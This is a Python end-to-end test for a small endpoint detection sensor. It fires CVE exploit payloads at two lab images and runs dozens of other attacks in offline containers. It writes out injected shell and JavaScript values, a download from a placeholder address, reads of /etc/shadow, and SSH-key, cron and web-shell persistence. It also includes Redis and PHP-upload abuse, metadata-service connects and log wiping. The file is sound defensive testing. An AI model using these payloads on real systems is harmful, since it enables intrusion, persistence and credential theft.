#!/usr/bin/env python3
"""End-to-end test: attacks on two CVE labs, more attacks, normal services and an overload, watched by mini-edr.

Usage: python3 test/e2e.py [path to cve-repro-2026]
Each case runs in its own container without network. Whether the attack worked is
checked with a marker file, independently of what the sensor reports.
"""
import collections, json, os, re, subprocess, sys, tempfile, time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

from cases import CHROOT, FASTOPEN, FEXECVE, HARDLINK, INSTALLER, INTERPRETER, LINKS, LOADER, LONG, MEMFD, MEMORY, MOVED, SETUID, SNIFF, SWAP, SYMLINK

ROOT = Path(__file__).resolve().parent.parent
LABS = Path(sys.argv[1] if len(sys.argv) > 1 else ROOT.parent / "cve-repro-2026").resolve()
CYCLONE, PARSER = "cyclonedx-npm-cmdinj-lab", "binary-parser-lab"
RUN = f"edr-test-{int(time.time())}"
PYTHON, JQ = "python:3.13-alpine", "ghcr.io/jqlang/jq:1.8.1"
IMAGE = "mini-edr"
COMPOSE = ["compose", "-f", str(ROOT / "compose.yaml"), "-f", str(ROOT / "test" / "compose.yaml")]


def docker(*args, check=True, timeout=120):
    r = subprocess.run(["docker", *args], capture_output=True, text=True, encoding="utf-8", timeout=timeout)
    if check and r.returncode:
        sys.exit(f"docker {' '.join(args)[:200]}\n{r.stdout}{r.stderr}")
    return r.stdout.strip()


# CVE-2026-55849: the --workspace value reaches a shell in the vulnerable version.
CYCLONE_SH = """cd /lab/target
env -u npm_execpath /opt/$V/node_modules/.bin/cyclonedx-npm --ignore-npm-errors --output-file /dev/null --workspace "$W" >/dev/null 2>&1
[ -e /tmp/marker ] && echo EXPLOITED; exit 0"""

# CVE-2026-134814: the length option is compiled into JavaScript in the vulnerable version.
PARSER_JS = """(async () => {
  const body = JSON.stringify({ lengthField: process.env.W, dataB64: Buffer.from([1, 7]).toString('base64') });
  for (let i = 0; i < 50; i++) {
    try { await fetch('http://127.0.0.1:3000/parse', { method: 'POST', body }); console.log('ANSWERED'); break; }
    catch { await new Promise((r) => setTimeout(r, 100)); }
  }
  if (require('fs').existsSync('/tmp/marker')) console.log('EXPLOITED');
})()"""


def cyclone(name, version, value):
    out = docker("run", "--name", name, "--network", "none", "-e", f"V={version}", "-e", f"W={value}",
                 "--entrypoint", "bash", CYCLONE, "-c", CYCLONE_SH)
    return "EXPLOITED" in out


def service(name, image, *args):
    docker("run", "-d", "--name", name, "--network", "none", *args[:-1], image, *args[-1])
    time.sleep(12)
    return docker("inspect", "-f", "{{.State.Status}} {{.State.ExitCode}}", name) in ("running 0", "exited 0")


def attack(name, image, *args):
    r = subprocess.run(["docker", "run", "--name", name, "--network", "none", *args[:-1], image, *args[-1]],
                       capture_output=True, text=True, encoding="utf-8", timeout=120)
    if "EXPLOITED" not in r.stdout:
        print(f"{image}: exit code {r.returncode}, {(r.stdout + r.stderr).strip()[-500:]}")
    return "EXPLOITED" in r.stdout


def parser(name, version, value):
    docker("run", "-d", "--name", name, "--network", "none", f"{PARSER}:{version}")
    out = docker("exec", "-e", f"W={value}", name, "node", "-e", PARSER_JS)
    return "EXPLOITED" in out if "ANSWERED" in out else None


def js(code):
    """JavaScript to run through the vulnerability; it also writes the marker file."""
    code = "const r = process.mainModule.require, fs = r('fs'); " + code + "; fs.writeFileSync('/tmp/marker', 'x')"
    return f"len+(new Function('process', {json.dumps(code)})(process),0)"


def run(cmd):
    return f"len+(process.mainModule.require('child_process').execSync('{cmd} > /tmp/marker 2>&1; true'),0)"


# The own rules with the usual severity of their alerts in this test.
R1, R2, R3, R4, R5, R6, R7, R8, R9, R10, R11, R12, R13, R14, R15, R16, R17, R18, R19, R20 = (f"EDR-{i:03} {s}" for i, s in enumerate(
    "low medium high high medium high low medium high high medium high high medium high high high high high medium".split(), 1))
WEB = "Suspicious Web Server Child Process - Linux"  # the Sigma rule for commands started by a web service
# lab, version, input, runner, value, attack works?, expected rules
CASES = [
    ("cyclonedx-npm", "vuln", "normal", cyclone, "a", False, {R1, R7}),
    ("cyclonedx-npm", "vuln", "attack", cyclone, "$(id > /tmp/marker)", True, {R1, R2, R3, R7}),
    # 5.0.0 still runs the fixed command "which npm" through a shell, and npm keeps a cache in /tmp. Both are low-severity hints.
    ("cyclonedx-npm", "patched", "normal", cyclone, "a", False, {R1, R7}),
    ("cyclonedx-npm", "patched", "attack", cyclone, "$(id > /tmp/marker)", False, {R1, R7}),
    ("binary-parser", "vuln", "normal", parser, "len", False, set()),
    ("binary-parser", "vuln", "attack: command", parser, run("id"), True, {R1, R3, R7}),
    ("binary-parser", "vuln", "attack: file only", parser, js("0"), True, {R7}),
    ("binary-parser", "patched", "normal", parser, "len", False, set()),
    ("binary-parser", "patched", "attack: command", parser, run("id"), False, set()),
    ("binary-parser", "patched", "attack: file only", parser, js("0"), False, set()),
]


# More harmless commands through the same vulnerability. There is no network, and the
# addresses are reserved for documentation; test/intel lists 198.51.100.0/24.
COMMANDS = [("cat /etc/passwd", {R1, R7}), ("uname -a", {R1, "EDR-003 low", R7}), ("wget -T 1 http://203.0.113.5/x", {R1, R7, R8}),
            ("echo aWQ= | base64 -d | sh", {R1, R3, R7}), ("ls /", {R1, R7}), ("sleep 0", {R1, R7})]
# The same without a new program, or with a renamed one. Expected: these own rules, besides EDR-007 for the marker.
CONNECT = "const s = r('net').connect(%s); s.on('error', () => {})"
SCRIPTS = [
    ("write a web shell", "fs.writeFileSync('/app/shell.js', '')", {R5}),
    ("write a cron job", "fs.mkdirSync('/etc/cron.d', {recursive: true}); fs.writeFileSync('/etc/cron.d/x', '')", {R4}),
    ("write an SSH login key", "fs.mkdirSync('/root/.ssh'); fs.writeFileSync('/root/.ssh/authorized_keys', '')", {R4}),
    ("copy, rename and run id", "fs.copyFileSync('/bin/busybox', '/srv/a'); fs.renameSync('/srv/a', '/srv/b');"
     " r('child_process').execFileSync('/srv/b', [], {argv0: 'id'})", {R6}),
    ("connect to a listed address", CONNECT % "443, '198.51.100.7'", {R9}),
    ("connect to an unlisted one", CONNECT % "443, '203.0.113.5'", set()),
    ("rename to a program file", "fs.mkdirSync('/srv/up'); fs.writeFileSync('/srv/up/a.tmp', ''); fs.renameSync('/srv/up/a.tmp', '/srv/up/a.php')", {R5}),
    ("hard link to a program file", "fs.writeFileSync('/srv/a.tmp', ''); fs.linkSync('/srv/a.tmp', '/srv/a.php')", {R5}),
    ("PHP upload under a program name", "fs.writeFileSync('/dev/shm/phpAb12Cd', ''); fs.renameSync('/dev/shm/phpAb12Cd', '/dev/shm/x.php')", {R10}),
    ("read the password file", "fs.readFileSync('/etc/shadow')", {R12}),
    ("read the environment of PID 1", "fs.readFileSync('/proc/1/environ')", {"EDR-012 medium"}),
    ("crash a child process", "r('child_process').spawnSync('sh', ['-c', 'kill -SEGV $$'])", {R1, R11}),
    ("metadata service", CONNECT % "80, '169.254.169.254'", {R14}),
    ("metadata service as IPv6", CONNECT % "80, '64:ff9b::a9fe:a9fe'", {"EDR-014 high"}),
    ("connect to port 4444", CONNECT % "4444, '203.0.113.5'", set()),
    ("written script, relative name", "fs.writeFileSync('/srv/x', 'true'); r('child_process').execFileSync('sh', ['x'], {cwd: '/srv'})", {R1, "EDR-006 medium"}),
    ("password file by a second name", "fs.linkSync('/etc/shadow', '/srv/s2'); fs.readFileSync('/srv/s2')", {R12}),
    ("delete the command history", "fs.writeFileSync('/root/.ash_history', 'x'); fs.unlinkSync('/root/.ash_history')", {R17}),
    ("empty the command history", "fs.writeFileSync('/root/.ash_history', 'x'); fs.writeFileSync('/root/.ash_history', '')", {R17}),
    ("shorten a log of the system", "fs.mkdirSync('/var/log', {recursive: true}); fs.writeFileSync('/var/log/auth.log', 'x'); const f = fs.openSync('/var/log/auth.log', 'a'); fs.ftruncateSync(f)", {R17}),
    ("setuid program", "fs.writeFileSync('/srv/s', ''); fs.chmodSync('/srv/s', 0o4755)", {R18}),
    ("start through the loader", "fs.copyFileSync('/bin/busybox', '/srv/a'); r('child_process').execFileSync('/lib/ld-musl-x86_64.so.1', ['--argv0', 'true', '/srv/a'])", {R6, "EDR-015 low"}),
    ("option injection in tar", "try { r('child_process').execFileSync('tar', ['-cf', '/srv/a.tar', '--to-command=sh', '/etc/hostname']) } catch {}", {R13}),
]
# Attacks that need another program. The upload keeps the name that the sender chose.
UPLOAD = r"""printf '%s' '<?php move_uploaded_file($_FILES["f"]["tmp_name"], "/srv/" . $_FILES["f"]["name"]);' > /srv/up.php
php -S 127.0.0.1:8000 /srv/up.php 2>/dev/null & sleep 1
php -r '$b = "--x\r\nContent-Disposition: form-data; name=\"f\"; filename=\"s.php\"\r\n\r\nx\r\n--x--\r\n";
file_get_contents("http://127.0.0.1:8000/", false, stream_context_create(["http" => ["method" => "POST", "content" => $b, "header" => "Content-Type: multipart/form-data; boundary=x"]]));'
[ -e /srv/s.php ] && echo EXPLOITED"""
REDIS = """redis-server --port 6379 --enable-protected-configs yes --logfile /dev/null & sleep 1; mkdir -p /etc/cron.d
redis-cli config set dir /etc/cron.d; redis-cli config set dbfilename x; redis-cli save; [ -e /etc/cron.d/x ] && echo EXPLOITED"""
NPM = """mkdir /srv/a && cd /srv/a && echo '{"scripts": {"start": "node s.js"}}' > package.json
echo 'require("fs").writeFileSync("/srv/x.php", ""); console.log("EXPLOITED")' > s.js && npm start"""
OTHER = [
    ("PHP upload of a program", "php:8.4-cli-alpine", ["sh", "-c", UPLOAD], {R10}),
    ("Redis writes a cron job", "redis:8-alpine", "--entrypoint", "sh", ["-c", REDIS], {R4}),
    ("program without a file", PYTHON, ["python3", "-c", MEMFD], {R15}),
    ("programs with unusual names", PYTHON, ["python3", "-c", FEXECVE], {R1, R3}),
    ("two files change places", PYTHON, ["python3", "-c", SWAP], {R4}),
    ("files after chroot()", PYTHON, ["python3", "-c", CHROOT], {R4, R12}),
    ("connect with TCP Fast Open", PYTHON, ["python3", "-c", FASTOPEN], {R9}),
    ("setuid program without chmod()", PYTHON, ["python3", "-c", SETUID], {R18}),
    ("symbolic links", PYTHON, ["python3", "-c", LINKS], {R4, "EDR-029 medium"}),
    ("path of 1,000 characters", PYTHON, ["python3", "-c", LONG], {R5}),
    *((name, PYTHON, ["python3", "-c", code], {R1, "EDR-006 medium", R3}) for name, code in (
        ("shell behind a symbolic link", SYMLINK), ("shell behind a hard link", HARDLINK),
        ("shell behind a renamed hard link", MOVED), ("shell behind a link, by the loader", LOADER))),
    ("code that names a package manager", PYTHON, ["python3", "-c", INSTALLER], {R5}),
    ("script with an unusual interpreter", PYTHON, ["python3", "-c", INTERPRETER], {R1, R6}),
    ("memory of another process", PYTHON, ["python3", "-c", MEMORY], {R19}),
    ("record network traffic", PYTHON, ["python3", "-c", SNIFF], {R20}),
    ("service started by npm start", "node:22-slim", ["sh", "-c", NPM], {R5}),
    # Opens the setting for appending and writes nothing. Without the option it is read-only in a container.
    ("kernel setting for core dumps", PYTHON, "--security-opt", "systempaths=unconfined", "--security-opt", "apparmor=unconfined",
     ["sh", "-c", ": >> /proc/sys/kernel/core_pattern && echo EXPLOITED"], {R16}),
]
# Normal services and tools: every alert here is a false positive.
NORMAL = [
    ("postgres first start", "postgres:17-alpine", "-e", "POSTGRES_HOST_AUTH_METHOD=trust", []),
    ("caddy", "caddy:2-alpine", []),
    ("gitea first start", "gitea/gitea:1.26.4", []),
    ("mongo first start", "mongo:7", []),
    ("npm project", "node:22-slim", ["sh", "-c", "cd /tmp && npm init -y && npm pkg set scripts.t='node -v' && npm run t && npm ls"]),
    ("python venv", PYTHON, ["sh", "-c", "python3 -m venv /tmp/v && /tmp/v/bin/pip list"]),
    ("redis", "redis:8-alpine", ["redis-server", "--save", "1", "0"]),
]


def start(sensor, *args):
    docker(*COMPOSE, "run", "-d", "--name", sensor, *args)
    for _ in range(100):
        if '"ready"' in docker("logs", sensor):
            return
        time.sleep(0.1)
    sys.exit("sensor did not start: " + docker("logs", sensor))


def records(sensor):
    return [json.loads(l) for l in docker("logs", sensor).splitlines()]


FLOOD = "import os, time\nend = time.time() + %d\nwhile time.time() < end: os.close(os.open('/srv/x', os.O_WRONLY | os.O_CREAT))"


def overload():
    """While the sensor stands still, file events fill the buffer. Program starts must not get lost."""
    sensor, flood, lab = f"{RUN}-slow", f"{RUN}-flood", f"{RUN}-attack"
    try:
        docker("run", "-d", "--name", lab, "--network", "none", f"{PARSER}:vuln")
        start(sensor, "mini-edr", "-alerts-only")
        docker("pause", sensor)
        docker("run", "--rm", "--network", "none", PYTHON, "python3", "-c", FLOOD % 3)
        worked = "EXPLOITED" in docker("exec", "-e", f"W={run('id')}", lab, "node", "-e", PARSER_JS)
        docker("unpause", sensor)
        time.sleep(2)
        docker("run", "-d", "--name", flood, "--network", "none", PYTHON, "python3", "-c", FLOOD % 20)
        time.sleep(1)
        t = time.time()
        docker("stop", sensor)  # Docker would kill it after 10 seconds
        t = time.time() - t
        log, code = records(sensor), docker("inspect", "-f", "{{.State.ExitCode}}", sensor)
    finally:
        docker("rm", "-f", "-v", sensor, flood, lab, check=False)
    lost = log[-1].get("lost_by_kind", {})
    seen = any(r.get("rule") == R3[:7] for r in log)
    good = worked and seen and lost.get("file", 0) > 0 and "process" not in lost and code == "0" and t < 8 and log[-1]["type"] == "stats"
    print(f"\noverload: lost {lost}, attack {'seen' if seen else 'MISSED'}, stopped in {t:.1f} s during a flood of events, exit code {code}{'' if good else '   <-- unexpected'}")
    return good


def new_lists():
    """An address that is added to the IP lists while the sensor runs raises an alert, without a restart."""
    sensor, service = f"{RUN}-lists", f"{RUN}-caller"
    code = "import socket, time\nwhile True:\n s = socket.socket(); s.setblocking(False); s.connect_ex(('203.0.113.9', 443)); s.close(); time.sleep(0.5)"
    with tempfile.TemporaryDirectory() as tmp:
        os.chmod(tmp, 0o755)
        (Path(tmp) / "a.txt").write_text("192.0.2.1\n")
        try:
            start(sensor, "-v", f"{tmp}:/lists:ro", "mini-edr", "-alerts-only", "-intel", "/lists")
            docker("run", "-d", "--name", service, "--network", "none", PYTHON, "python3", "-c", code)
            time.sleep(3)
            hits = lambda: [r for r in records(sensor) if r.get("rule") == R9[:7]]
            before, t = len(hits()), time.time()
            (Path(tmp) / "new.tmp").write_text("# name: new\n# severity: high\n203.0.113.0/24\n")
            (Path(tmp) / "new.tmp").rename(Path(tmp) / "new.txt")  # as intel/update.py does
            while not hits() and time.time() - t < 45:
                time.sleep(1)
            t, after = time.time() - t, hits()
            docker("stop", sensor)
            log = records(sensor)
        finally:
            docker("rm", "-f", "-v", sensor, service, check=False)
    entries = [r.get("intel_entries") for r in log if r["type"] in ("ready", "stats")]
    good = before == 0 and len(after) > 0 and after[0]["severity"] == "high" and entries[0] == 1 and entries[-1] == 2
    print(f"new IP list: used after {t:.0f} s{'' if good else f'   <-- unexpected: {before} alerts before, {len(after)} after, entries {entries}'}")
    return good


def full_disk():
    """The sensor must end with an error when nobody can read what it writes."""
    name, source = f"{RUN}-full", f"{RUN}-program"
    try:
        docker("create", "--name", source, IMAGE)
        docker("create", "--name", name, "--network", "none", "--cap-add", "BPF", "--cap-add", "PERFMON", PYTHON, "sh", "-c", "/mini-edr > /dev/full")
        with tempfile.TemporaryDirectory() as tmp:
            docker("cp", f"{source}:/mini-edr", f"{tmp}/mini-edr")
            docker("cp", f"{tmp}/mini-edr", f"{name}:/mini-edr")
        r = subprocess.run(["docker", "start", "-a", name], capture_output=True, text=True, timeout=30)
    finally:
        docker("rm", "-f", "-v", name, source, check=False)
    good = r.returncode == 1 and "no space left" in r.stderr
    print(f"output to a full disk: exit code {r.returncode}, {r.stderr.strip().splitlines()[-1:]}{'' if good else '   <-- unexpected'}")
    return good


def terminal():
    """docs/alerts.jq must not pass control characters of the attacker on to the terminal."""
    alert = {"type": "alert", "time": "2026-01-01T00:00:00.000000Z", "severity": "high", "rule": "EDR-003", "reason": "x\x1b]0;x\x07",
             "chain": "a\x1b[2J", "args": ["\x9b2J", "\u202e"], "attack": ["T1033"]}
    r = subprocess.run(["docker", "run", "--rm", "-i", "--network", "none", JQ, "-r", (ROOT / "docs" / "alerts.jq").read_text("utf-8")],
                       input=json.dumps(alert), capture_output=True, text=True, encoding="utf-8")
    rest = re.sub(r"\x1b\[[0-9;]*m", "", r.stdout)
    good = r.returncode == 0 and "EDR-003" in rest and not re.search(r"[\x00-\x09\x0b-\x1f\x7f-\x9f\u202e]", rest)
    print(f"control characters in the terminal: {'removed' if good else 'NOT REMOVED ' + repr(r.stdout + r.stderr)}")
    return good


def main():
    docker("compose", "-f", str(ROOT / "compose.yaml"), "build", timeout=900)
    have = docker("images", "--format", "{{.Repository}}:{{.Tag}}").split()
    for image, lab in ((f"{CYCLONE}:latest", "cyclonedx-npm-CVE-2026-55849"), (f"{PARSER}:vuln", "binary-parser-CVE-2026-134814"),
                       (f"{PARSER}:patched", "binary-parser-CVE-2026-134814")):
        if image not in have:
            found = list(LABS.glob(f"*/{lab}/lab/compose.yaml"))
            if not found:
                sys.exit(f"{image} is missing and {lab} was not found below {LABS}")
            docker("compose", "-f", str(found[0]), "build", timeout=900)
    for image in {JQ, *(x[1] for x in OTHER + NORMAL)} - set(have):
        docker("pull", "-q", image, timeout=600)

    jobs = [(c[3], c[1], c[4]) for c in CASES] + [(parser, "vuln", run(c)) for c, _ in COMMANDS] + [(parser, "vuln", js(x[1])) for x in SCRIPTS] + [(attack, *x[1:-1]) for x in OTHER] + [(service, *n[1:]) for n in NORMAL]
    names = [f"{RUN}-{i}" for i in range(len(jobs))]
    sensor, early = f"{RUN}-sensor", f"{RUN}-early"
    try:
        docker("run", "-d", "--name", early, "--network", "none", f"{PARSER}:vuln")  # already running when the sensor starts
        time.sleep(1)
        start(sensor, "-v", f"{ROOT / 'test' / 'intel'}:/test-intel:ro", "mini-edr", "-intel", "/test-intel")
        with ThreadPoolExecutor(8) as ex:
            worked = list(ex.map(lambda a: a[1][0](a[0], *a[1][1:]), zip(names, jobs)))
        early_worked = "EXPLOITED" in docker("exec", "-e", f"W={run('id')}", early, "node", "-e", PARSER_JS)
        ids = [docker("inspect", "-f", "{{.Id}}", n)[:12] for n in names + [early]]
        time.sleep(0.5)
        docker("stop", sensor)
        log = records(sensor)
    finally:
        docker("rm", "-f", "-v", sensor, early, *names, check=False)

    def alerts(cid):
        mine = [r for r in log if r.get("container") == cid]
        own, sigma, kinds = set(), {}, collections.Counter(r["type"] for r in mine)
        for r in mine:
            if r["type"] == "alert":
                if r["rule"].startswith("sigma:"):
                    assert r["rule_author"] and r["rule_url"]
                    sigma[r["reason"]] = r["severity"]
                else:
                    own.add(f"{r['rule']} {r['severity']}")
        return own, sigma, kinds

    def text(own, sigma):
        return "; ".join([", ".join(sorted(own))] * bool(own) + [f"[{v}] {k}" for k, v in sorted(sigma.items())]) or "-"

    # The kernel side builds these paths itself, across the mount of /dev/shm as well.
    renames = {(r["from"], r["path"]) for r in log if r["type"] == "rename"}
    paths_ok = {("/srv/up/a.tmp", "/srv/up/a.php"), ("/srv/a.tmp", "/srv/a.php"), ("/dev/shm/phpAb12Cd", "/dev/shm/x.php")} <= renames
    ok = log[-1]["type"] == "stats" and log[-1]["lost"] == 0
    print(f"{log[0]['sigma_rules']} Sigma rules, {len(log[0]['sigma_skipped'])} skipped\n")
    print(f"{'lab':15}{'version':9}{'input':19}{'worked':8}{'execs':7}alerts")
    for case, cid, w in zip(CASES, ids, worked):
        own, sigma, kinds = alerts(cid)
        execs = kinds["exec"]
        good = w == case[5] and own == case[6] and kinds["exec"] > 0 and (WEB in sigma) == (case[3] is parser and R3 in case[6])
        ok &= good
        print(f"{case[0]:15}{case[1]:9}{case[2]:19}{'yes' if w else 'no':8}{execs:<7}{text(own, sigma)}{'' if good else '   <-- unexpected'}")
    own, sigma, kinds = alerts(ids[-1])
    good = early_worked and R3 in own and WEB in sigma
    ok &= good
    print(f"{'binary-parser':15}{'vuln':9}{'started earlier':19}{'yes' if early_worked else 'no':8}{kinds['exec']:<7}{text(own, sigma)}{'' if good else '   <-- unexpected'}")

    print("\nother commands through binary-parser:")
    n = len(CASES)
    for (cmd, want), cid, w in zip(COMMANDS, ids[n:], worked[n:]):
        own, sigma, _ = alerts(cid)
        good = w and own == want
        ok &= bool(good)
        print(f"  {cmd:32}{text(own, sigma)}{'' if good else '   <-- unexpected' if w else '   <-- did not run'}")
    print("\nJavaScript through binary-parser:")
    n += len(COMMANDS)
    for (name, _, want), cid, w in zip(SCRIPTS, ids[n:], worked[n:]):
        own, sigma, _ = alerts(cid)
        good = w and own == want | {R7}
        ok &= bool(good)
        print(f"  {name:36}{text(own, sigma)}{'' if good else '   <-- unexpected'}")
    print("\nother programs under attack:")
    n += len(SCRIPTS)
    for (name, *_, want), cid, w in zip(OTHER, ids[n:], worked[n:]):
        own, sigma, _ = alerts(cid)
        good = w and want <= own
        ok &= good
        print(f"  {name:36}{text(own, sigma)}{'' if good else '   <-- unexpected' if w else '   <-- did not run'}")
    print("\nnormal programs:")
    n += len(OTHER)
    for job, cid, w in zip(NORMAL, ids[n:], worked[n:]):
        own, sigma, kinds = alerts(cid)
        good = w and kinds["exec"] > 0 and not any(r["type"] == "alert" and r["container"] == cid and r["severity"] in ("high", "critical")
                                             for r in log if "container" in r)
        ok &= good
        print(f"  {job[0]:24}{kinds['exec']:>4} execs{kinds['file']:>6} files{kinds['connect']:>5} connections   {text(own, sigma)}{'' if good else '   <-- unexpected'}")
    # The documented fields, and nothing about programs outside containers.
    fields = {"exec": ("exe", "args"), "file": ("path",), "read": ("path",), "delete": ("path",), "chmod": ("path", "mode"), "symlink": ("path",), "trace": ("target_pid",),
              "socket": ("proto",), "crash": ("signal",), "connect": ("dest", "proto"), "alert": ("rule", "severity", "reason")}
    missing = sorted({(r["type"], f) for r in log for f in (*fields.get(r["type"], ()), *(("host", "container", "container_id", "pid", "process_id", "uid", "chain")
                                                            if r["type"] not in ("ready", "stats") else ())) if f not in r})
    ok &= not missing and set(fields) <= {r["type"] for r in log} and any("cwd" in r for r in log)
    print(f"\nfields missing in the output: {missing or 'none'}")
    ok &= paths_ok
    print(f"rename paths {'correct' if paths_ok else 'WRONG'}: {len(renames)} different")
    names = [r["exe"] for r in log if r["type"] == "exec" and not r["exe"].startswith("/")]
    ok &= not names
    print(f"{log[-1]['events']} events, {log[-1]['lost']} lost, {log[-1]['alerts']} alerts and {log[-1]['repeated']} repetitions; programs without a full path: {names or 'none'}")
    with ThreadPoolExecutor() as ex:
        others = [ex.submit(f) for f in (overload, new_lists, full_disk, terminal)]
        ok &= all([x.result() for x in others])
    print("[PASS]" if ok else "[FAIL]")
    return 0 if ok else 1


sys.exit(main())
